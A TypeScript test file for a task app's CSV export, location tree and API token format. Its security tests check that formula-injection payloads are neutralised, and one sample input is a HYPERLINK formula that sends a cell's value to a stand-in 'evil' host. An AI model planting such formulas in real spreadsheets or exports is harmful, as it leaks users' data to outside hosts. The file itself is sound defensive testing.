// Phase 15: the pure parts of Settings → Integrations (lib/integrations.ts).
// - SEC-20: a CSV cell a spreadsheet would run as a formula is neutralised
//   (security.md F17; the prototype's csvCell, integrations.js:178, wasn't)
// - the CSV's shape (exportFile: header, Type rows, CRLF, the file name)
// - the export's Location tree, place names and the History's places text
import { describe, expect, it } from "vitest";
import { csvCell, exportCsv, exportPlaces, partsOf, placeNames, placesText, projectKey, TOKEN_PATTERN } from "@/lib/integrations";

describe("csvCell (SEC-20, F17)", () => {
  it.each([
    ["=HYPERLINK(\"https://evil/?\"&A1)", `"'=HYPERLINK(""https://evil/?""&A1)"`],
    ["=1+1", "'=1+1"],
    ["+1", "'+1"],
    ["-2+3", "'-2+3"],
    ["@SUM(A1)", "'@SUM(A1)"],
    ["\tcmd", "'\tcmd"],
    ["\r=x", `"'\r=x"`],
  ])("neutralises %j", (value, cell) => {
    expect(csvCell(value)).toBe(cell);
  });

  it("leaves ordinary values alone and quotes as RFC 4180", () => {
    expect(csvCell("Website")).toBe("Website");
    expect(csvCell("2026-11-30")).toBe("2026-11-30");
    expect(csvCell("a, b")).toBe('"a, b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("two\nlines")).toBe('"two\nlines"');
    expect(csvCell(null)).toBe("");
    expect(csvCell(undefined)).toBe("");
    expect(csvCell("a=b")).toBe("a=b");
  });
});

describe("exportCsv (exportFile)", () => {
  it("writes the header, then tasks, time entries and comments, with CRLF line ends", () => {
    const file = exportCsv(
      {
        tasks: [{ name: "=cmd", project: "Website", status: "To do", assignee: "Omar", due: "2026-12-01", priority: "High" }],
        time: [{ task: "=cmd", project: "Website", person: "Omar", date: "2026-11-30", duration: "1h 30m", note: "design" }],
        comments: [{ task: "=cmd", project: "Website", person: "Amina", date: "2026-11-30T09:00:00.000Z", text: "@here look" }],
      },
      new Date("2026-12-03T10:00:00Z"),
    );
    expect(file.name).toBe("tasky-export-2026-12-03.csv");
    expect(file.text.split("\r\n")).toEqual([
      "Type,Task,Project,Status,Person,Date,Details",
      "Task,'=cmd,Website,To do,Omar,2026-12-01,High",
      "Time entry,'=cmd,Website,,Omar,2026-11-30,1h 30m · design",
      "Comment,'=cmd,Website,,Amina,2026-11-30T09:00:00.000Z,'@here look",
    ]);
  });
});

describe("the Location tree", () => {
  const spaces = [
    { id: "s2", name: "Ops", position: 1 },
    { id: "s1", name: "noor", position: 0 },
    { id: "s3", name: "Empty", position: 2 },
  ];
  const folders = [
    { id: "f1", spaceId: "s1", name: "Clients", position: 0 },
    { id: "f2", spaceId: "s1", name: "No projects", position: 1 },
  ];
  const projects = [
    { id: "p2", spaceId: "s1", folderId: null, name: "Website", position: 1 },
    { id: "p1", spaceId: "s1", folderId: "f1", name: "Acme", position: 0 },
    { id: "p3", spaceId: "s2", folderId: null, name: "Hiring", position: 0 },
  ];
  const rows = exportPlaces(spaces, folders, projects);

  it("lists spaces → folders → projects in sidebar order, leaving out empty places", () => {
    expect(rows.map((r) => [r.key, r.depth, r.parent])).toEqual([
      ["sp:s1", 0, null],
      ["fd:f1", 1, "sp:s1"],
      ["pj:p1", 2, "fd:f1"],
      ["pj:p2", 1, "sp:s1"],
      ["sp:s2", 0, null],
      ["pj:p3", 1, "sp:s2"],
    ]);
    expect(rows[0]).toMatchObject({ ini: "N", projects: ["pj:p1", "pj:p2"] });
  });

  it("names the picked places at the highest level", () => {
    expect(placeNames(rows, ["pj:p1", "pj:p2"])).toEqual(["noor"]);
    expect(placeNames(rows, ["pj:p1"])).toEqual(["Clients"]);
    expect(placeNames(rows, ["pj:p2", "pj:p3"])).toEqual(["Website", "Ops"]);
    expect(placeNames(rows, [])).toEqual([]);
  });

  it("shortens the History's places past three", () => {
    expect(placesText(["A", "B", "C"])).toBe("A, B, C");
    expect(placesText(["A", "B", "C", "D", "E"])).toBe("A, B, +3 more");
  });

  it("keeps tasks first and the extras in order", () => {
    expect(partsOf(["comments", "time", "bogus"])).toEqual(["tasks", "time", "comments"]);
    expect(partsOf(undefined)).toEqual(["tasks"]);
    expect(projectKey("abc")).toBe("pj:abc");
  });
});

describe("token format", () => {
  it("is tsk_ and 32 hex characters", () => {
    expect(TOKEN_PATTERN.test(`tsk_${"a1".repeat(16)}`)).toBe(true);
    expect(TOKEN_PATTERN.test(`tsk_${"A1".repeat(16)}`)).toBe(false);
    expect(TOKEN_PATTERN.test("tsk_short")).toBe(false);
  });
});
